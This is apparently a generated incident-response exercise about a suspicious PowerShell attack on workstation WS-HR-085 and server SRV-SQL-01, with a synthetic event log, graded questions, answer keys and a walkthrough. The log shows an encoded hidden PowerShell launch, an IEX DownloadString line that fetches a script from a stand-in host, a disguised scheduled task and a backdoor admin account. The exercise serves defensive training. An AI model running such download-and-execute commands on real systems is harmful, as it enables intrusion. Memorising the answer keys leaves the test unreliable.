# 3. Windows, EDR & PowerShell Investigation: Suspicious PowerShell on WS-HR-085

Code: `win-ps@4/20251/2` · template win-ps@4 · variant task · self-check: passed

The SIEM correlated a new admin account with a service install on SRV-SQL-01. Hollis Manufacturing requires a service desk ticket for every new account.

## Exhibit A: SIEM: Windows events from workstations and servers (times UTC)

```text
 1  time                 host        channel     EventID  user           detail
 2  -------------------  ----------  ----------  -------  -------------  -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
 3  2025-04-22 10:58:24  WS-HR-085   Sysmon      22       ines.kowalski  DNS query: login-verify.invalid | Image: OUTLOOK.EXE
 4  2025-04-22 11:00:08  WS-HR-085   Security    4688     ines.kowalski  New process: EXCEL.EXE | Parent: explorer.exe
 5  2025-04-22 11:03:20  WS-HR-085   Security    4624     ines.kowalski  Logon type 2 | Source: local console
 6  2025-04-22 11:13:39  WS-IT-085   Security    4720     helpdesk.ops   Account created: sam.moreau
 7  2025-04-22 11:19:17  WS-HR-085   Security    4624     ines.kowalski  Logon type 2 | Source: local console
 8  2025-04-22 11:25:27  SRV-SQL-01  Security    4624     svc_web        Logon type 3 | Source: SRV-APP-01
 9  2025-04-22 11:39:11  WS-HR-085   Security    4688     ines.kowalski  New process: WINWORD.EXE | Parent: explorer.exe | Cmd: WINWORD.EXE /n Invoice_0412.docm
10  2025-04-22 11:39:39  WS-HR-085   Security    4688     ines.kowalski  New process: powershell.exe | Parent: WINWORD.EXE | Cmd: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA...
11  2025-04-22 11:39:41  WS-HR-085   PowerShell  4104     ines.kowalski  ScriptBlock: IEX (New-Object Net.WebClient).DownloadString('http://acct-verify.test/s.ps1')
12  2025-04-22 11:39:41  WS-HR-085   Sysmon      22       ines.kowalski  DNS query: acct-verify.test | Image: powershell.exe
13  2025-04-22 11:40:47  WS-HR-085   Security    4698     ines.kowalski  Task created: \Microsoft\Windows\UpdateCheck | Action: powershell.exe -w hidden -f C:\Users\Public\upd.ps1
14  2025-04-22 11:42:58  WS-HR-085   Security    4720     ines.kowalski  Account created: helpdesk01
15  2025-04-22 11:43:08  WS-HR-085   Security    4732     ines.kowalski  Member added: helpdesk01 | Group: Administrators
16  2025-04-22 11:45:20  SRV-SQL-01  Security    4624     ines.kowalski  Logon type 3 | Source: 172.20.4.85 (WS-HR-085)
17  2025-04-22 11:45:20  SRV-SQL-01  Security    4672     ines.kowalski  Special privileges assigned to new logon
18  2025-04-22 11:45:25  SRV-SQL-01  System      7045     SYSTEM         Service installed: wupdsvc | Path: C:\Windows\Temp\wupdsvc.exe | Start: demand
19  2025-04-22 11:56:32  WS-HR-085   Security    4624     ines.kowalski  Logon type 2 | Source: local console
20  2025-04-22 11:58:17  SRV-SQL-01  Security    4624     svc_web        Logon type 3 | Source: SRV-APP-03
21  2025-04-22 12:08:26  WS-HR-085   Sysmon      22       ines.kowalski  DNS query: data-store.example | Image: Teams.exe
22  2025-04-22 12:10:01  SRV-SQL-01  Security    4624     svc_sql        Logon type 3 | Source: SRV-APP-03
23  2025-04-22 12:28:20  WS-HR-085   Security    4688     ines.kowalski  New process: Teams.exe | Parent: explorer.exe
24  2025-04-22 12:31:46  WS-HR-085   Security    4688     ines.kowalski  New process: OUTLOOK.EXE | Parent: explorer.exe
```

## Exhibit B: Known administrative activity this week

```text
 1  Activity      Details
 2  ------------  -------------------------------------------------------------------------------------
 3  SCCM client   Runs C:\Windows\CCM\SystemTemp\inventory.ps1 as SYSTEM every hour on all workstations
 4  Backups       svc_backup logs on to file and app servers from SRV-BKP-01 (type 3)
 5  Service desk  REQ-64001: create account sam.moreau (new starter), requested by HR
```

## Task 1 (single, 1 pt, Encoded PowerShell)

Which event in Exhibit A shows the first malicious process the attack launched?

- Line 10: PowerShell started by Word
- Line 9: Word opening a macro-enabled .docm file
- Line 13: scheduled task created
- Line 18: service installed on SRV-SQL-01

**Key:** Line 10: PowerShell started by Word

**Why:** A new process has been created (4688) shows powershell.exe with -nop -w hidden -enc started by WINWORD.EXE. Office spawning hidden, encoded PowerShell is the classic macro execution chain; the 4104 script block that follows shows the download.

**Per option / row:**
- Line 10: PowerShell started by Word: Correct: an Office application spawning hidden, encoded PowerShell is the malicious execution.
- Line 9: Word opening a macro-enabled .docm file: WINWORD.EXE is the legitimate program the user opened; the macro’s first visible action is the hidden PowerShell child process it starts.
- Line 13: scheduled task created: This is persistence created after execution, not the initial execution.
- Line 18: service installed on SRV-SQL-01: The service install happens later, on the second host.

**Hints:** 1) Look at the Parent field of each process creation. 2) Which PowerShell command line is hidden and encoded?

**Takeaway:** Office parent + powershell -enc -w hidden = malicious execution.

Evidence: A:10,11

## Task 2 (multi, 1 pt, Persistence mechanisms)

Which TWO events establish persistence for the attacker? Select 2.

- 4698 on WS-HR-085: Task created: \Microsoft\Windows\UpdateCheck
- 4720 on WS-HR-085: Account created: helpdesk01
- 4720 on WS-IT-085: Account created: sam.moreau
- 4624 on SRV-SQL-01: Logon type 3
- 4672 on SRV-SQL-01: Special privileges assigned to new logon

**Key:** 4698 on WS-HR-085: Task created: \Microsoft\Windows\UpdateCheck, 4720 on WS-HR-085: Account created: helpdesk01

**Why:** The attacker left two ways back in: a scheduled task (4698) that relaunches upd.ps1, and a new local account (4720) placed in Administrators (4732). Both must be removed during eradication.

**Per option / row:**
- 4698 on WS-HR-085: Task created: \Microsoft\Windows\UpdateCheck: Correct: a scheduled task that relaunches the downloaded script survives reboots.
- 4720 on WS-HR-085: Account created: helpdesk01: Correct: helpdesk01 was created by the compromised user and added to Administrators, a backdoor account.
- 4720 on WS-IT-085: Account created: sam.moreau: sam.moreau was created by the service desk under REQ-64001 (Exhibit B), a legitimate new starter.
- 4624 on SRV-SQL-01: Logon type 3: A network logon is lateral movement, not persistence on the workstation.
- 4672 on SRV-SQL-01: Special privileges assigned to new logon: 4672 marks a privileged logon session; it creates nothing that survives a reboot.

**Hints:** 1) Which events create something that survives a reboot or logoff? 2) Check Exhibit B before calling an account creation malicious.

**Takeaway:** Expect more than one persistence mechanism; find them all before recovery.

Evidence: A:13,14,15

## Task 3 (single, 1 pt, Lateral movement)

Where and how did the attacker move laterally?

- No lateral movement occurred; all activity is on one host
- SRV-SQL-01, via a network logon and a new service
- WS-HR-085, via a local console logon
- SRV-SQL-01, via a logon by the new helpdesk01 account

**Key:** SRV-SQL-01, via a network logon and a new service

**Why:** On SRV-SQL-01, a logon type 3 from 172.20.4.85 by ines.kowalski gets special privileges (4672), and seconds later 7045 installs wupdsvc.exe from a temp folder. Remote service creation after an admin network logon is a classic lateral movement pattern.

**Per option / row:**
- No lateral movement occurred; all activity is on one host: Events on SRV-SQL-01 show a privileged network logon from the compromised workstation followed by a service install.
- SRV-SQL-01, via a network logon and a new service: Correct: a type 3 logon from WS-HR-085 with special privileges, then 7045 installing wupdsvc from C:\Windows\Temp.
- WS-HR-085, via a local console logon: A type 2 (interactive) logon at the console is the user at their own desk, not movement to another host.
- SRV-SQL-01, via a logon by the new helpdesk01 account: No event shows helpdesk01 logging on anywhere; the network logon to SRV-SQL-01 is by ines.kowalski.

**Hints:** 1) Filter Exhibit A for SRV-SQL-01. 2) Which logon is followed by a service install?

**Takeaway:** Type 3 admin logon followed by 7045 on the same host = remote execution.

Evidence: A:16,17,18

## Task 4 (single, 1 pt, Containment vs eradication)

What should the responder do first?

- Monitor both hosts for a day to see what else happens
- Isolate WS-HR-085 and SRV-SQL-01 with the EDR agent
- Shut down WS-HR-085 and SRV-SQL-01 immediately
- Delete helpdesk01 and the persistence entry right away

**Key:** Isolate WS-HR-085 and SRV-SQL-01 with the EDR agent

**Why:** Containment comes first: isolating both hosts with EDR cuts the attacker off while preserving volatile evidence. Removing persistence is eradication and follows containment.

**Per option / row:**
- Monitor both hosts for a day to see what else happens: Violates IR-4: the attacker is active with admin rights; waiting lets them spread.
- Isolate WS-HR-085 and SRV-SQL-01 with the EDR agent: Correct: network isolation stops C2 and further spread while keeping memory for forensics (IR-1, IR-3).
- Shut down WS-HR-085 and SRV-SQL-01 immediately: Violates IR-3: powering off destroys memory evidence such as the running PowerShell and its decoded payload.
- Delete helpdesk01 and the persistence entry right away: Violates IR-1: eradication before containment tips off the attacker, who still has C2 access.

**Hints:** 1) Which IR phase comes before eradication? 2) Which option keeps memory intact?

**Takeaway:** Contain (isolate) before you eradicate, and do not destroy memory before it is captured.

Evidence: A:10,18 · rules IR-1, IR-3, IR-4

## Walkthrough

1. Find the parent-child anomaly first: WINWORD.EXE spawning hidden, encoded PowerShell.
2. Read the 4104 script block: it downloads from acct-verify.test.
3. List persistence: the autostart entry plus the new admin account.
4. Follow ines.kowalski to SRV-SQL-01: type 3 logon, 4672, then 7045.
5. Check Exhibit B before escalating SCCM scripts, backup logons or ticketed accounts: they are false positives.
